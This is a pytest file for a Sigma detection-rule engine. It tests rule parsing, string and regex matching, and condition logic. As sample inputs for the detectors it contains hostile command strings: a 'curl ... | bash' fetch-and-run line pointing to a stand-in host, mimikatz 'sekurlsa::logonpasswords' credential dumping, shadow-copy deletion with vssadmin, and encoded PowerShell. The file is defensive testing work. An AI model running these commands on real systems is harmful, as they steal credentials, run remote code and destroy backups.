"""Sigma engine tests — parser, matcher, condition evaluator."""

from __future__ import annotations

import pytest

from agentic_defender.sigma import (
    SigmaRule,
    _eval_condition,
    load_rules_from_path,
    parse_rule,
)


def test_parse_basic_rule():
    raw = {
        "title": "Test Rule",
        "id": "abc-123",
        "description": "A test",
        "level": "high",
        "tags": ["attack.execution", "attack.t1059.001"],
        "detection": {
            "selection": {"raw|contains": "foo"},
            "condition": "selection",
        },
    }
    rule = parse_rule(raw)
    assert rule is not None
    assert rule.id == "abc-123"
    assert rule.level.value == "high"
    assert "execution" in rule.mitre_tactics
    assert "T1059.001" in rule.mitre_techniques


def test_match_contains():
    rule = parse_rule({
        "title": "r", "id": "1",
        "detection": {
            "selection": {"raw|contains": "powershell"},
            "condition": "selection",
        },
    })
    assert rule.matches({"raw": "cmd.exe /c POWERSHELL -enc AAA"})
    assert not rule.matches({"raw": "explorer.exe"})


def test_match_list_of_values_any():
    rule = parse_rule({
        "title": "r", "id": "1",
        "detection": {
            "selection": {"raw|contains": ["mimikatz", "sekurlsa"]},
            "condition": "selection",
        },
    })
    assert rule.matches({"raw": "mimikatz.exe"})
    assert rule.matches({"raw": "sekurlsa::logonpasswords"})
    assert not rule.matches({"raw": "notepad.exe"})


def test_match_all_modifier():
    rule = parse_rule({
        "title": "r", "id": "1",
        "detection": {
            "selection": {"raw|contains|all": ["vssadmin", "delete", "shadows"]},
            "condition": "selection",
        },
    })
    assert rule.matches({"raw": "vssadmin.exe delete shadows /all"})
    # Missing "shadows" — should NOT match
    assert not rule.matches({"raw": "vssadmin.exe delete backup"})


def test_match_regex():
    rule = parse_rule({
        "title": "r", "id": "1",
        "detection": {
            "selection": {"raw|re": r"curl\s+\S+\s*\|\s*bash"},
            "condition": "selection",
        },
    })
    assert rule.matches({"raw": "curl https://bad.example/payload.sh | bash"})
    assert not rule.matches({"raw": "curl https://ok.example/index.html"})


def test_multiple_selections_with_1_of():
    rule = parse_rule({
        "title": "r", "id": "1",
        "detection": {
            "sel_a": {"raw|contains": "foo"},
            "sel_b": {"raw|contains": "bar"},
            "condition": "1 of sel*",
        },
    })
    assert rule.matches({"raw": "just foo"})
    assert rule.matches({"raw": "just bar"})
    assert not rule.matches({"raw": "baz"})


def test_condition_not():
    matches = {"selection": True, "filter": True}
    assert _eval_condition("selection and not filter", matches) is False
    matches["filter"] = False
    assert _eval_condition("selection and not filter", matches) is True


def test_condition_all_of():
    matches = {"sel_a": True, "sel_b": True, "sel_c": False}
    assert _eval_condition("all of sel*", matches) is False
    matches["sel_c"] = True
    assert _eval_condition("all of sel*", matches) is True


def test_load_from_directory():
    rules = load_rules_from_path("detections/")
    assert len(rules) >= 5
    titles = {r.title for r in rules}
    assert "Encoded PowerShell Execution" in titles
    assert "LSASS Credential Access Attempt" in titles


def test_severity_mapping():
    rule = parse_rule({
        "title": "r", "id": "1", "level": "critical",
        "detection": {"s": {"raw": "x"}, "condition": "s"},
    })
    assert rule.level.value == "critical"
